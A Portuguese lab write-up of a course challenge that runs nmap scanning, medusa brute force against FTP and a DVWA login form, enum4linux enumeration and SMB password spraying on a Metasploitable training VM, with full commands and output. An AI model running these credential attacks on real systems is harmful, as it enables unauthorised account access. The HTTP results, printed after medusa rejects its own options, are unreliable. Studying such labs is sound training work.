Descrição detalhada do desafio de Cybersegurança da DIO em parceria com o banco Santander.

Primeiro passo foi conseguir o IP da VM Metasploitable - chamaremos apenas de VM.
Realizando o login consegui o IP 192.168.56.101

No Kali Linux verifiquei a conexão pelo comando 'ping -c 4 192.168.56.101' retornando:

PING 192.168.56.101 (192.168.56.101) 56(84) bytes of data.
64 bytes from 192.168.56.101: icmp_seq=1 ttl=64 time=0.407 ms
64 bytes from 192.168.56.101: icmp_seq=2 ttl=64 time=0.396 ms
64 bytes from 192.168.56.101: icmp_seq=3 ttl=64 time=0.378 ms
64 bytes from 192.168.56.101: icmp_seq=4 ttl=64 time=0.397 ms

--- 192.168.56.101 ping statistics ---
4 packets transmitted, 4 received, 0% packet loss, time 3053ms
rtt min/avg/max/mdev = 0.378/0.394/0.407/0.010 ms

Segui então para a verificação de portas inseguras na rede utilizando o nmap:

  'nmap -sV -p 20-445 192.168.56.102'

No entanto o resultado não foi efetivo:

Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-12 16:43 -0500
Nmap scan report for 192.168.56.102
Host is up (0.00027s latency).
All 426 scanned ports on 192.168.56.102 are in ignored states.
Not shown: 426 filtered tcp ports (no-response)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 5.69 seconds

Identifiquei que o erro era o numero IP, consertando cheguei na resposta:

Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-12 16:46 -0500
Nmap scan report for 192.168.56.101
Host is up (0.00021s latency).
Not shown: 417 closed tcp ports (reset)
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
22/tcp  open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
23/tcp  open  telnet      Linux telnetd
25/tcp  open  smtp        Postfix smtpd
53/tcp  open  domain      ISC BIND 9.4.2
80/tcp  open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
111/tcp open  rpcbind     2 (RPC #100000)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
Service Info: Host:  metasploitable.localdomain; OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 13.82 seconds
 

Em seguida fui realizar o teste de conexão pelo ftp: 

ftp 192.168.56.101
Connected to 192.168.56.101.
220 (vsFTPd 2.3.4)
Name (192.168.56.101:kali): kali
331 Please specify the password.
Password: 
530 Login incorrect.
ftp: Login failed


Sendo assim irei criar um arquivo de senha e usuário para tentar um brute force neste acesso utilizando o medusa, com o comando:

medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6

Retornando:

2026-12-12 17:22:32 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 4, 1 complete) Password: 123456 (1 of 4 complete)
2026-12-12 17:22:32 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 4, 1 complete) Password: password (2 of 4 complete)
2026-12-12 17:22:32 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 4, 1 complete) Password: qwerty (3 of 4 complete)
2026-12-12 17:22:32 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 4, 2 complete) Password: msfadmin (4 of 4 complete)
2026-12-12 17:22:32 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 4, 2 complete) Password: password (1 of 4 complete)
2026-12-12 17:22:32 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 4, 2 complete) Password: 123456 (2 of 4 complete)
2026-12-12 17:22:32 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 4, 2 complete) Password: msfadmin (3 of 4 complete)
2026-12-12 17:22:32 ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
2026-12-12 17:22:35 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 4, 4 complete) Password: qwerty (4 of 4 complete)
2026-12-12 17:22:35 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: admin (3 of 4, 4 complete) Password: 123456 (1 of 4 complete)
2026-12-12 17:22:35 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: admin (3 of 4, 4 complete) Password: qwerty (2 of 4 complete)
2026-12-12 17:22:35 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: admin (3 of 4, 4 complete) Password: password (3 of 4 complete)
2026-12-12 17:22:35 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: admin (3 of 4, 5 complete) Password: msfadmin (4 of 4 complete)
2026-12-12 17:22:35 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: root (4 of 4, 5 complete) Password: 123456 (1 of 4 complete)
2026-12-12 17:22:38 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: root (4 of 4, 5 complete) Password: password (2 of 4 complete)
2026-12-12 17:22:38 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: root (4 of 4, 5 complete) Password: qwerty (3 of 4 complete)
2026-12-12 17:22:38 ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: root (4 of 4, 5 complete) Password: msfadmin (4 of 4 complete)


Onde conseguimos com sucesso encontrar uma senha e login para entrarmos no sistema.

---------------------------------------------------------------------------

Agora vamos iniciar a automação de tentativas em formulário web (DVWA)

Primeiro fiz os dois arquivos de senhas e usuários como na tarefa anterior utilizando o comando echo, em seguida utilizei o comando no programa medusa para realizar a automação, e obtive o seguinte resultado:


medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
-m PAGE: '/dvwa/login.php' \
-m FORM: 'username=^USER^&password=^PASS^&Login=Login' \
-m 'FAIL=Login failed' -t 6


E a reposta obtida foi: 

Medusa v2.3 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>

WARNING: Invalid method: PAGE.
WARNING: WARNING: Invalid method: PAGE.
WARNING: Invalid method: FORM.
WARNING: Invalid method: PAGE.
WARNING: Invalid method: FAIL=Login failed.
Invalid method: PAGE.
WARNING: Invalid method: PAGE.
WARNING: Invalid method: PAGE.
WARNING: Invalid method: FORM.
WARNING: Invalid method: FAIL=Login failed.
WARNING: Invalid method: FORM.
WARNING: Invalid method: FAIL=Login failed.
WARNING: Invalid method: FORM.
WARNING: Invalid method: FAIL=Login failed.
WARNING: Invalid method: FORM.
WARNING: Invalid method: FAIL=Login failed.
WARNING: Invalid method: FORM.
WARNING: Invalid method: FAIL=Login failed.
2026-12-12 22:03:55 ACCOUNT CHECK: [http] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 4, 1 complete) Password: password (1 of 4 complete)
2026-12-12 22:03:55 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: user Password: password [SUCCESS]
2026-12-12 22:03:55 ACCOUNT CHECK: [http] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 4, 2 complete) Password: qwerty (2 of 4 complete)
2026-12-12 22:03:55 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: user Password: qwerty [SUCCESS]
2026-12-12 22:03:55 ACCOUNT CHECK: [http] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 4, 3 complete) Password: qwerty (1 of 4 complete)
2026-12-12 22:03:55 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: msfadmin Password: qwerty [SUCCESS]
2026-12-12 22:03:55 ACCOUNT CHECK: [http] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 4, 4 complete) Password: 123456 (3 of 4 complete)
2026-12-12 22:03:55 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: user Password: 123456 [SUCCESS]
2026-12-12 22:03:55 ACCOUNT CHECK: [http] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 4, 5 complete) Password: msfadmin (4 of 4 complete)
2026-12-12 22:03:55 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: user Password: msfadmin [SUCCESS]
2026-12-12 22:03:55 ACCOUNT CHECK: [http] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 4, 6 complete) Password: msfadmin (2 of 4 complete)
2026-12-12 22:03:55 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
2026-12-12 22:03:55 ACCOUNT CHECK: [http] Host: 192.168.56.101 (1 of 1, 0 complete) User: admin (3 of 4, 7 complete) Password: password (1 of 4 complete)
2026-12-12 22:03:55 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: admin Password: password [SUCCESS]
2026-12-12 22:03:55 ACCOUNT CHECK: [http] Host: 192.168.56.101 (1 of 1, 0 complete) User: admin (3 of 4, 8 complete) Password: 123456 (2 of 4 complete)
2026-12-12 22:03:55 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: admin Password: 123456 [SUCCESS]
2026-12-12 22:03:55 ACCOUNT CHECK: [http] Host: 192.168.56.101 (1 of 1, 0 complete) User: admin (3 of 4, 9 complete) Password: qwerty (3 of 4 complete)
2026-12-12 22:03:55 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: admin Password: qwerty [SUCCESS]
2026-12-12 22:03:55 ACCOUNT CHECK: [http] Host: 192.168.56.101 (1 of 1, 0 complete) User: root (4 of 4, 10 complete) Password: 123456 (1 of 4 complete)
2026-12-12 22:03:55 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: root Password: 123456 [SUCCESS]
2026-12-12 22:03:55 ACCOUNT CHECK: [http] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 4, 11 complete) Password: 123456 (3 of 4 complete)
2026-12-12 22:03:55 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: msfadmin Password: 123456 [SUCCESS]
2026-12-12 22:03:55 ACCOUNT CHECK: [http] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 4, 12 complete) Password: password (4 of 4 complete)
2026-12-12 22:03:55 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: msfadmin Password: password [SUCCESS]
2026-12-12 22:03:55 ACCOUNT CHECK: [http] Host: 192.168.56.101 (1 of 1, 0 complete) User: root (4 of 4, 13 complete) Password: password (2 of 4 complete)
2026-12-12 22:03:55 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: root Password: password [SUCCESS]
2026-12-12 22:03:55 ACCOUNT CHECK: [http] Host: 192.168.56.101 (1 of 1, 0 complete) User: root (4 of 4, 14 complete) Password: qwerty (3 of 4 complete)
2026-12-12 22:03:55 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: root Password: qwerty [SUCCESS]
2026-12-12 22:03:55 ACCOUNT CHECK: [http] Host: 192.168.56.101 (1 of 1, 0 complete) User: admin (3 of 4, 15 complete) Password: msfadmin (4 of 4 complete)
2026-12-12 22:03:55 ACCOUNT FOUND: [http] Host: 192.168.56.101 User: admin Password: msfadmin [SUCCESS]



E com o acesso user: admin; password: password; consegui entrar no sistema.


-------------------------------------------------------------------------------------------------------------------------------------------------------

Começo então o processo de Enumeração e PasswordSpraying - primeiro eu utilizo o comando:

'enum4linux -a 192.168.56.101 | tee enum4_output.txt'

O que me retornou várias informações e alguns usuários, o arquivo com as informações estarão em  enum4_output.txt;

e então criei a lista de usuários com o comando:

'echo -e "user\nmsfadmin\nservice" > smb_users.txt'

e então a lista de senhas com o comando:

echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt

 assim utilizando o seguinte comando utilizando o medusa:

medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50


então conseguindo o seguinte resultado:

Medusa v2.3 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>

2026-12-13 10:01:43 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 3, 0 complete) Password: password (1 of 4 complete)
2026-12-13 10:01:43 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 3, 0 complete) Password: 123456 (2 of 4 complete)
2026-12-13 10:01:43 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 3, 0 complete) Password: Welcome123 (3 of 4 complete)
2026-12-13 10:01:43 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 3, 1 complete) Password: msfadmin (4 of 4 complete)
2026-12-13 10:01:43 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 3, 1 complete) Password: password (1 of 4 complete)
2026-12-13 10:01:43 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 3, 1 complete) Password: 123456 (2 of 4 complete)
2026-12-13 10:01:43 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 3, 1 complete) Password: Welcome123 (3 of 4 complete)
2026-12-13 10:01:43 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: service (3 of 3, 2 complete) Password: password (1 of 4 complete)
2026-12-13 10:01:43 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 3, 2 complete) Password: msfadmin (4 of 4 complete)
2026-12-13 10:01:43 ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
2026-12-13 10:01:43 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: service (3 of 3, 3 complete) Password: 123456 (2 of 4 complete)
2026-12-13 10:01:43 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: service (3 of 3, 3 complete) Password: Welcome123 (3 of 4 complete)
2026-12-13 10:01:43 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: service (3 of 3, 4 complete) Password: msfadmin (4 of 4 complete)

onde foi possivel ver que conseguimos acesso em uma conta utilizando as credenciais: msfadmin e senha msfadmin

para verificar se o acesso era real, testei o comando:

smbclient -L //192.168.56.101 -U msfadmin

retornando assim:

Password for [WORKGROUP\msfadmin]:

        Sharename       Type      Comment
        ---------       ----      -------
        print$          Disk      Printer Drivers
        tmp             Disk      oh noes!:wq:
        opt             Disk      
        IPC$            IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        ADMIN$          IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        msfadmin        Disk      Home Directories
Reconnecting with SMB1 for workgroup listing.

        Server               Comment
        ---------            -------

        Workgroup            Master
        ---------            -------
        WORKGROUP            METASPLOITABLE


finalizando então as três etapas do nosso desafio.
